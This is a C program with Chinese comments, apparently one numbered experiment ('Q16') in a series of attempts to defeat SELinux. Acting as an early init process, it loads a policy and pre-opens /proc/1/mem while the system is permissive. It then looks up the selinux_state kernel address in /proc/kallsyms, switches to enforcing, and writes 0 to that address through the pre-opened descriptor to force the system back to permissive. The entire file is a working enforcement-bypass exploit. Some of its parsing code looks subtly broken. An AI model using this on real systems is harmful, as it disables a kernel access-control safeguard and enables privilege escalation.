/* Q16: 尝试最短的"内核写"路径。全部在同一进程内完成：
 *   1) 加载真策略（此时 enforce=0，permissive 阶段）
 *   2) 预开 /proc/1/mem 与 /proc/self/mem 的 fd（permissive 下的 DAC/MAC 都能过）
 *   3) 从 /proc/kallsyms 取 selinux_state 地址（kptr_restrict=0 且我们在 kernel 域）
 *   4) 切 enforce=1
 *   5) 用步骤2的 fd 写 0 → 读回 enforce 判定
 * 说明：permissive 阶段预建 fd 是报告 Q10 实测可行的（已建 fd 上的操作不被拒）。
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <unistd.h>
static int rd_enf(void){int f=open("/sys/fs/selinux/enforce",O_RDONLY);int c='?';
 if(f>=0){if(read(f,&c,1)!=1)c='?';close(f);}return c;}
static long hexl(const char*s){return strtol(s,0,16);}
int main(void){
 mkdir("/proc",0755);mkdir("/sys",0755);mkdir("/sys/fs",0755);mkdir("/sys/fs/selinux",0755);mkdir("/selinux",0755);
 mount("proc","/proc","proc",0,NULL);mount("sysfs","/sys","sysfs",0,NULL);
 mount("selinuxfs","/sys/fs/selinux","selinuxfs",0,NULL);mount("selinuxfs","/selinux","selinuxfs",0,NULL);
 printf("=== Q16 kernel-write attempt (procfs mem) ===\n");
 struct utsname u; uname(&u); printf("[k] %s %s\n",u.sysname,u.release);
 int fd=open("/sepolicy",O_RDONLY); if(fd<0){printf("no policy\n");return 1;}
 static char pol[2*1024*1024]; ssize_t n=0,r;
 while((r=read(fd,pol+n,sizeof pol-n))>0)n+=r; close(fd);
 fd=open("/sys/fs/selinux/load",O_WRONLY); write(fd,pol,n); close(fd);
 printf("[p] loaded enforce=%c\n",rd_enf());
 /* 2) 预开 fd */
 int m1=open("/proc/1/mem",O_RDWR); printf("[pre] /proc/1/mem -> fd=%d errno=%d(%s)\n",m1,m1<0?errno:0,m1<0?strerror(errno):"ok");
 int ms=open("/proc/self/mem",O_RDWR); printf("[pre] /proc/self/mem -> fd=%d\n",ms);
 int k=read(open("/proc/sys/kernel/kptr_restrict",O_RDONLY),(char[8]){0},8); if(k>0)close(0);
 /* 3) 取 selinux_state 地址 */
 unsigned long state=0, text=0;
 { FILE*f=fopen("/proc/kallsyms","r"); char ln[256];
   if(!f) printf("[ks] open /proc/kallsyms errno=%d\n",errno);
   while(f&&fgets(ln,sizeof ln,f)){ char *sp=strchr(ln,' ');
     if(!sp)continue; *sp=0; char ty=sp[1]; char*nm=sp[3]?sp+3:sp+1;
     if(!strncmp(nm,"selinux_state",13)&&!strncmp(nm,"selinux_stat",12)) { if(ty=='B'||ty=='D'||ty=='b'){state=hexl(ln);} }
     if(!strcmp(nm,"_text")) text=hexl(ln);
     if(strstr(nm,"get_selinux_enforcing_from_kernel")) printf("[ks] getter=0x%s (type %c)\n",ln,ty);
   } if(f)fclose(f);
   printf("[ks] _text=0x%lx selinux_state=0x%lx\n",text,state);
 }
 /* 4) 切 enforcing */
 fd=open("/sys/fs/selinux/enforce",O_WRONLY);
 if(write(fd,"1",1)!=1)printf("[p] write1 errno=%d\n",errno); close(fd);
 printf("[p] now enforce=%c\n",rd_enf());
 /* 5) 用预开 fd 写 0 */
 if(state && m1>=0){
   unsigned long off = state;      /* enforcing 是 selinux_state 第一个字段（我方反汇编 ldrb w0,[x0] 佐证） */
   errno=0; char z=0;
   ssize_t w = pwrite(m1,&z,1,off);
   printf("[W] pwrite(/proc/1/mem, 0, off=0x%lx) -> %zd errno=%d(%s)\n",off,w,errno,strerror(errno));
   if(w==1){
     int e2=rd_enf();
     printf("    ★ enforce after write = %c %s\n",e2, e2=='0'?"→→ 已翻转为 permissive！":"→ 未生效");
     /* 再验一次：能否真的写 0 通过 selinuxfs（permissive 下应成功） */
     int f3=open("/sys/fs/selinux/enforce",O_WRONLY);
     errno=0;ssize_t q=write(f3,"0",1);printf("    selinuxfs write(\"0\") now -> %zd errno=%d\n",q,errno);close(f3);
     printf("    final enforce=%c\n",rd_enf());
   }
 } else printf("[W] 跳过：state=%lx fd=%d\n",state,m1);
 printf("\n=== done ===\n"); sync(); return 0;}
